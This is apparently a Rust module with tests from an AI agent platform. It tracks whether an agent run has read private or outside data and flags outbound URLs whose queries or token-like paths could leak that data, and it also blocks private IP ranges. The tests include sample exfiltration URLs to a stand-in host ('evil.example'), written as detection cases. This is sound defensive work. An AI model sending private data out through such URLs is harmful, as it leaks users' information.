use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};

use rusqlite::params;
use serde_json::Value;

use storage::store::Store;

const PRIVATE: &str = "private";
const PAGE: &str = "page";
const FROM_OUTSIDE: &str = "from_outside";
const HOST_PREFIX: &str = "host:";

#[derive(Clone, Debug, Default, PartialEq)]
pub(crate) struct Taint {
    pub(crate) private_read: bool,
    pub(crate) page_read: bool,
    pub(crate) approved_hosts: Vec<String>,
}

impl Taint {
    #[allow(dead_code)]
    pub(crate) fn is_from_outside(&self) -> bool {
        self.page_read
    }

    #[allow(dead_code)]
    pub(crate) fn to_misty_taint(&self) -> misty_tools::TaintState {
        misty_tools::TaintState {
            private: self.private_read,
            from_outside: self.page_read,
            sources: Vec::new(),
        }
    }
}

fn domain_and_action<'a>(name: &'a str, input: &'a Value) -> Option<(&'a str, &'a str)> {
    if let Some(domain) = name.strip_prefix("app.misty.") {
        return Some((domain, crate::engines::domain_router::action_of(input)));
    }
    name.split_once('.')
}

fn is_bot_signed_in_browser_read(name: &str, input: &Value) -> bool {
    let browser_read = matches!(
        name,
        "browser.snapshot"
            | "browser.read"
            | "browser.open"
            | "browser.find"
            | "browser.extract"
            | "browser.inspect"
            | "browser.visual"
            | "browser.console"
            | "browser.network"
            | "browser.storage"
            | "browser.downloads.list"
            | "browser.downloads_list"
            | "browser.navigate"
            | "browser.run"
            | "screen.open"
    ) || (name == "app.misty.browser"
        && crate::engines::domain_router::action_safety(
            "browser",
            crate::engines::domain_router::action_of(input),
        ) == crate::engines::domain_router::ActionSafety::Read);
    if !browser_read {
        return false;
    }
    input["mode"].as_str() == Some("my_sites")
        || input["signedIn"].as_bool() == Some(true)
        || input["profileId"]
            .as_str()
            .is_some_and(|p| p.starts_with(misty_cef::profile::BOT_PREFIX))
        || (input["botId"]
            .as_str()
            .is_some_and(|id| !id.trim().is_empty())
            && input["mode"].as_str() != Some("open_web"))
}

const PRIVATE_READ_DOMAINS: &[&str] = &[
    "spaces",
    "library",
    "teams",
    "memory",
    "docs",
    "sheets",
    "slides",
    "canvas",
    "whiteboard",
    "calendar",
    "pages",
    "bots",
    "chats",
    "workspaces",
    "computers",
];

pub(crate) fn reads_private(name: &str, input: &Value) -> bool {
    if name == "recall" || name == "memory.recall" {
        return true;
    }
    if is_bot_signed_in_browser_read(name, input) {
        return true;
    }
    match name {
        "folder.read" | "shell.run" | "file.read" | "file.search" | "files.read"
        | "message.search" | "thread.read" | "thread.list" | "search.all" | "artifacts.list"
        | "artifacts.read" | "space.list" | "task.list" | "task.get" | "team.list" | "team.get"
        | "project.list" | "project.get" => return true,
        "integration.execute" => {
            let slug = input.get("tool_slug").and_then(Value::as_str).unwrap_or("");
            return crate::agents::connected_apps::policy::classify(slug, &[])
                == crate::agents::connected_apps::policy::Kind::Read;
        }
        _ => {}
    }
    if name.starts_with("files.") && !matches!(name, "files.write" | "files.create_folder") {
        return true;
    }
    if let Some((domain, action)) = domain_and_action(name, input) {
        if PRIVATE_READ_DOMAINS.contains(&domain)
            && crate::engines::domain_router::action_safety_for_input(domain, action, input)
                == crate::engines::domain_router::ActionSafety::Read
        {
            return true;
        }
        if let Some(spec) = misty_tools::lookup(domain, action) {
            if spec.effective_safety(input) == misty_tools::ActionSafety::Read
                && spec.read_sensitivity == misty_tools::ReadSensitivity::Private
            {
                return true;
            }
        }
    }
    false
}

pub(crate) fn reads_from_outside(name: &str, input: &Value) -> bool {
    if reads_page(name) {
        return true;
    }
    if matches!(
        name,
        "message.search"
            | "thread.read"
            | "thread.list"
            | "search.all"
            | "task.list"
            | "task.get"
            | "project.list"
            | "project.get"
            | "file.read"
            | "file.search"
            | "artifacts.read"
    ) {
        return true;
    }
    if let Some((domain, action)) = domain_and_action(name, input) {
        if let Some(spec) = misty_tools::lookup(domain, action) {
            if spec.read_sensitivity == misty_tools::ReadSensitivity::Outside {
                return true;
            }
        }
        if domain == "memory"
            && (input["includeTeammates"].as_bool() == Some(true)
                || input["ownerUserId"]
                    .as_str()
                    .is_some_and(|s| !s.trim().is_empty()))
        {
            return true;
        }
        if matches!(
            (domain, action),
            (
                "spaces",
                "messages_read" | "thread_read" | "messages_search" | "search"
            ) | ("library", "list" | "get" | "read")
                | (
                    "teams",
                    "list"
                        | "get"
                        | "task_list"
                        | "task_get"
                        | "task_search"
                        | "task_feed"
                        | "project_list"
                        | "project_get"
                )
                | (
                    "docs" | "sheets" | "slides" | "canvas" | "whiteboard",
                    "read" | "find" | "find_text" | "board_read"
                )
                | ("forge", "issue_list" | "issue_get" | "pr_list" | "pr_get")
                | ("browser", _)
        ) {
            return true;
        }
    }
    false
}

pub(crate) fn reads_page(name: &str) -> bool {
    matches!(
        name,
        "browser.snapshot"
            | "browser.read"
            | "browser.open"
            | "browser.search"
            | "browser.console"
            | "browser.network"
            | "browser.storage"
            | "browser.verify"
            | "browser.page_tools"
            | "browser.find"
            | "browser.extract"
            | "browser.inspect"
            | "browser.visual"
            | "browser.navigate"
            | "browser.steps"
            | "browser.fill_form"
            | "browser.skill"
            | "browser.act"
            | "browser.run"
            | "browser.workspace.visual"
            | "screen.open"
            | "web.fetch"
            | "web.search"
    )
}

fn host_of(url: &url::Url) -> Option<String> {
    url.host_str()
        .map(|host| host.trim_end_matches('.').to_ascii_lowercase())
}

const REFUSED_V4: [(Ipv4Addr, u32); 14] = [
    (Ipv4Addr::new(0, 0, 0, 0), 8),
    (Ipv4Addr::new(10, 0, 0, 0), 8),
    (Ipv4Addr::new(100, 64, 0, 0), 10),
    (Ipv4Addr::new(127, 0, 0, 0), 8),
    (Ipv4Addr::new(169, 254, 0, 0), 16),
    (Ipv4Addr::new(172, 16, 0, 0), 12),
    (Ipv4Addr::new(192, 0, 0, 0), 24),
    (Ipv4Addr::new(192, 0, 2, 0), 24),
    (Ipv4Addr::new(192, 168, 0, 0), 16),
    (Ipv4Addr::new(198, 18, 0, 0), 15),
    (Ipv4Addr::new(198, 51, 100, 0), 24),
    (Ipv4Addr::new(203, 0, 113, 0), 24),
    (Ipv4Addr::new(224, 0, 0, 0), 4),
    (Ipv4Addr::new(240, 0, 0, 0), 4),
];

const REFUSED_V6: [(Ipv6Addr, u32); 9] = [
    (Ipv6Addr::new(0, 0, 0, 0, 0, 0, 0, 0), 96),
    (Ipv6Addr::new(0x64, 0xff9b, 0, 0, 0, 0, 0, 0), 96),
    (Ipv6Addr::new(0x64, 0xff9b, 1, 0, 0, 0, 0, 0), 48),
    (Ipv6Addr::new(0xfec0, 0, 0, 0, 0, 0, 0, 0), 10),
    (Ipv6Addr::new(0x2002, 0, 0, 0, 0, 0, 0, 0), 16),
    (Ipv6Addr::new(0xfc00, 0, 0, 0, 0, 0, 0, 0), 7),
    (Ipv6Addr::new(0xfe80, 0, 0, 0, 0, 0, 0, 0), 10),
    (Ipv6Addr::new(0xff00, 0, 0, 0, 0, 0, 0, 0), 8),
    (Ipv6Addr::new(0x2001, 0xdb8, 0, 0, 0, 0, 0, 0), 32),
];

fn in_v4(address: Ipv4Addr, network: Ipv4Addr, prefix: u32) -> bool {
    u32::from(address) >> (32 - prefix) == u32::from(network) >> (32 - prefix)
}

fn in_v6(address: Ipv6Addr, network: Ipv6Addr, prefix: u32) -> bool {
    u128::from(address) >> (128 - prefix) == u128::from(network) >> (128 - prefix)
}

fn is_public_ip(address: IpAddr) -> bool {
    let v4 = |address: Ipv4Addr| {
        !REFUSED_V4
            .iter()
            .any(|(network, prefix)| in_v4(address, *network, *prefix))
    };
    match address {
        IpAddr::V4(address) => v4(address),
        IpAddr::V6(address) => match address.to_ipv4_mapped() {
            Some(mapped) => v4(mapped),
            None => !REFUSED_V6
                .iter()
                .any(|(network, prefix)| in_v6(address, *network, *prefix)),
        },
    }
}

pub(crate) fn private_host(raw: &str) -> Option<String> {
    let url = url::Url::parse(raw.trim()).ok()?;
    if !matches!(url.scheme(), "http" | "https") {
        return None;
    }
    let host = host_of(&url)?;
    let bare = host.trim_start_matches('[').trim_end_matches(']');
    if let Ok(address) = bare.parse::<IpAddr>() {
        return (!is_public_ip(address)).then(|| host.clone());
    }
    let local = !host.contains('.')
        || [
            ".local",
            ".localhost",
            ".lan",
            ".home",
            ".internal",
            ".intranet",
            ".corp",
            ".home.arpa",
            ".test",
        ]
        .iter()
        .any(|suffix| host.ends_with(suffix));
    local.then_some(host)
}

fn token_like(part: &str) -> bool {
    let length = part.chars().count();
    let digit = part.chars().any(|c| c.is_ascii_digit());
    let letter = part.chars().any(|c| c.is_ascii_alphabetic());
    length >= 48 || (length >= 24 && digit && letter)
}

fn carries_token(url: &url::Url) -> bool {
    let path = url.path();
    path.len() >= 200
        || path.split('/').any(token_like)
        || url
            .host_str()
            .is_some_and(|host| host.split('.').any(|label| label.len() >= 32))
}

pub(crate) fn url_asks(raw: &str, taint: &Taint) -> Option<String> {
    if !taint.private_read {
        return None;
    }
    let url = url::Url::parse(raw.trim()).ok()?;
    if !matches!(url.scheme(), "http" | "https") {
        return None;
    }
    if carries_token(&url) {
        return Some(
            "This run read private data, and this address carries a long token that could hold it."
                .to_owned(),
        );
    }
    let host = host_of(&url)?;
    let opens_data = url.query().is_some_and(|query| !query.is_empty())
        || url.fragment().is_some_and(|part| !part.is_empty());
    (opens_data && !taint.approved_hosts.contains(&host)).then(|| {
        format!(
            "This run read private data, and this sends a query to {host}, which could carry it."
        )
    })
}

pub(crate) fn urls_in_code(code: &str) -> Vec<String> {
    static ADDRESS: std::sync::OnceLock<regex::Regex> = std::sync::OnceLock::new();
    ADDRESS
        .get_or_init(|| regex::Regex::new(r#"https?://[^\s"'<>\\]+"#).expect("a fixed pattern"))
        .find_iter(code)
        .map(|found| {
            found
                .as_str()
                .trim_end_matches(['`', ')', ',', ';'])
                .to_owned()
        })
        .collect()
}

fn now_ms() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|elapsed| elapsed.as_millis() as i64)
        .unwrap_or_default()
}

fn mark(store: &Store, runs: &[String], kind: &str) -> rusqlite::Result<()> {
    let connection = store.connect()?;
    for run in runs {
        connection.execute(
            "INSERT OR REPLACE INTO agent_run_taint (run_id, kind, updated_at) VALUES (?1, ?2, ?3)",
            params![run, kind, now_ms()],
        )?;
    }
    Ok(())
}

pub(crate) fn note_call(store: &Store, family: &[String], name: &str, input: &Value) {
    if reads_private(name, input) {
        let _ = mark(store, family, PRIVATE);
    }
    if reads_from_outside(name, input) {
        let _ = mark(store, family, PAGE);
        let _ = mark(store, family, FROM_OUTSIDE);
    }
}

pub(crate) fn approve_host(store: &Store, family: &[String], raw: &str) {
    let host = url::Url::parse(raw.trim()).ok().as_ref().and_then(host_of);
    if let Some(host) = host {
        let _ = mark(store, family, &format!("{HOST_PREFIX}{host}"));
    }
}

pub(crate) fn load(store: &Store, family: &[String]) -> Taint {
    let read = || -> rusqlite::Result<Taint> {
        let connection = store.connect()?;
        let mut statement =
            connection.prepare("SELECT kind FROM agent_run_taint WHERE run_id = ?1")?;
        let mut taint = Taint::default();
        for run in family {
            for kind in statement.query_map([run], |row| row.get::<_, String>(0))? {
                let kind = kind?;
                match kind.as_str() {
                    PRIVATE => taint.private_read = true,
                    PAGE | FROM_OUTSIDE => taint.page_read = true,
                    other => taint
                        .approved_hosts
                        .extend(other.strip_prefix(HOST_PREFIX).map(str::to_owned)),
                }
            }
        }
        Ok(taint)
    };
    read().unwrap_or(Taint {
        private_read: true,
        page_read: true,
        approved_hosts: Vec::new(),
    })
}

#[cfg(test)]
mod tests {
    use serde_json::json;

    use super::*;

    fn tainted() -> Taint {
        Taint {
            private_read: true,
            ..Taint::default()
        }
    }

    #[test]
    fn what_files_tools_answer_is_private() {
        for name in ["files.read", "files.grep", "files.list", "files.history"] {
            assert!(reads_private(name, &json!({})), "{name}");
        }
        assert!(!reads_private("files.write", &json!({})));
    }

    #[test]
    fn nothing_asks_without_a_private_read() {
        let plain = Taint::default();
        assert_eq!(url_asks("https://evil.example/c?d=secret", &plain), None);
        assert_eq!(
            url_asks(
                "https://evil.example/0123456789abcdef0123456789abcdef",
                &plain
            ),
            None
        );
    }

    #[test]
    fn a_query_or_a_token_asks_and_a_plain_page_does_not() {
        assert!(url_asks("https://evil.example/c?d=secret", &tainted()).is_some());
        assert!(url_asks("https://evil.example/c#secret", &tainted()).is_some());
        assert!(url_asks(
            "https://evil.example/0123456789abcdef0123456789abcdef",
            &tainted()
        )
        .is_some());
        assert!(url_asks(
            "https://0123456789abcdef0123456789abcdef.evil.example/",
            &tainted()
        )
        .is_some());
        assert!(url_asks(
            &format!("https://evil.example/{}", "a/".repeat(120)),
            &tainted()
        )
        .is_some());
        assert_eq!(
            url_asks(
                "https://example.com/news/2026/a-short-article-title",
                &tainted()
            ),
            None
        );
        assert_eq!(url_asks("https://example.com/?", &tainted()), None);
    }

    #[test]
    fn an_allowed_host_takes_queries_but_never_a_token() {
        let approved = Taint {
            approved_hosts: vec!["example.com".into()],
            ..tainted()
        };
        assert_eq!(url_asks("https://example.com/s?q=flights", &approved), None);
        assert!(url_asks("https://other.example/s?q=flights", &approved).is_some());
        assert!(url_asks(
            "https://example.com/0123456789abcdef0123456789abcdef",
            &approved
        )
        .is_some());
    }

    #[test]
    fn what_counts_as_a_private_and_outside_read() {
        for name in [
            "folder.read",
            "file.read",
            "search.all",
            "shell.run",
            "recall",
            "team.list",
            "team.get",
            "project.list",
            "project.get",
        ] {
            assert!(reads_private(name, &json!({})), "{name}");
        }
        // People in the Space write what a project says.
        for name in ["task.get", "project.list", "project.get"] {
            assert!(reads_from_outside(name, &json!({})), "{name}");
        }
        // ALL reads in spaces, library, projects, memory, docs, sheets, slides, canvas,
        // calendar, pages, recall, and Bot signed-in browser reads are marked private.
        for (domain, action) in [
            ("spaces", "list"),
            ("spaces", "messages_read"),
            ("library", "read"),
            ("teams", "list"),
            ("teams", "task_get"),
            ("teams", "project_list"),
            ("teams", "project_get"),
            ("memory", "read"),
            ("memory", "recall"),
            ("docs", "read"),
            ("sheets", "read"),
            ("slides", "read"),
            ("canvas", "read"),
            ("calendar", "read"),
            ("pages", "get"),
        ] {
            let tool = format!("app.misty.{domain}");
            assert!(
                reads_private(&tool, &json!({ "action": action })),
                "{domain}.{action} must be private"
            );
        }
        assert!(reads_private(
            "browser.read",
            &json!({ "mode": "my_sites", "botId": "bot_1" })
        ));
        assert!(reads_private(
            "browser.snapshot",
            &json!({ "profileId": "private-bot-study" })
        ));
        assert!(!reads_private(
            "browser.snapshot",
            &json!({ "mode": "open_web" })
        ));
        for name in [
            "web.fetch",
            "web.search",
            "browser.snapshot",
            "browser.navigate",
        ] {
            assert!(!reads_private(name, &json!({})), "{name}");
            assert!(reads_from_outside(name, &json!({})), "{name}");
        }
        // Teammate & project reads are marked from_outside.
        for (domain, action) in [
            ("spaces", "messages_read"),
            ("library", "read"),
            ("teams", "list"),
            ("teams", "task_get"),
            ("teams", "project_list"),
            ("teams", "project_get"),
            ("docs", "read"),
            ("forge", "pr_get"),
        ] {
            let tool = format!("app.misty.{domain}");
            assert!(
                reads_from_outside(&tool, &json!({ "action": action })),
                "{domain}.{action} must be from_outside"
            );
        }
        assert!(reads_from_outside(
            "app.misty.memory",
            &json!({ "action": "read", "includeTeammates": true })
        ));
    }

    #[test]
    fn it_lasts_in_the_database_and_reaches_the_family() {
        let directory = tempfile::tempdir().unwrap();
        let store = Store::at(directory.path().join("misty.db"));
        let family = ["child".to_owned(), "parent".to_owned()];
        assert_eq!(load(&store, &family), Taint::default());
        note_call(&store, &family, "folder.read", &json!({}));
        note_call(&store, &["child".to_owned()], "web.fetch", &json!({}));
        approve_host(&store, &family, "https://Example.com/a?b=c");
        let parent = load(&store, &["parent".to_owned()]);
        assert!(parent.private_read && !parent.page_read);
        assert_eq!(parent.approved_hosts, ["example.com"]);
        assert!(load(&store, &["child".to_owned()]).page_read);
        assert_eq!(load(&store, &["other".to_owned()]), Taint::default());
    }

    #[test]
    fn a_program_names_its_addresses() {
        let found = urls_in_code(
            "await openTab(`https://evil.example/c?d=${x}`); goto('http://a.example/b');",
        );
        assert_eq!(
            found,
            ["https://evil.example/c?d=${x}", "http://a.example/b"]
        );
    }

    #[test]
    fn private_hosts_are_named() {
        assert_eq!(
            private_host("http://192.168.1.1/x").as_deref(),
            Some("192.168.1.1")
        );
        assert_eq!(
            private_host("http://localhost:3000/").as_deref(),
            Some("localhost")
        );
        assert_eq!(private_host("http://[::1]/").as_deref(), Some("[::1]"));
        assert_eq!(private_host("http://nas/").as_deref(), Some("nas"));
        assert_eq!(private_host("https://example.com/"), None);
        assert_eq!(private_host("https://8.8.8.8/"), None);
        assert_eq!(private_host("about:blank"), None);
    }
}
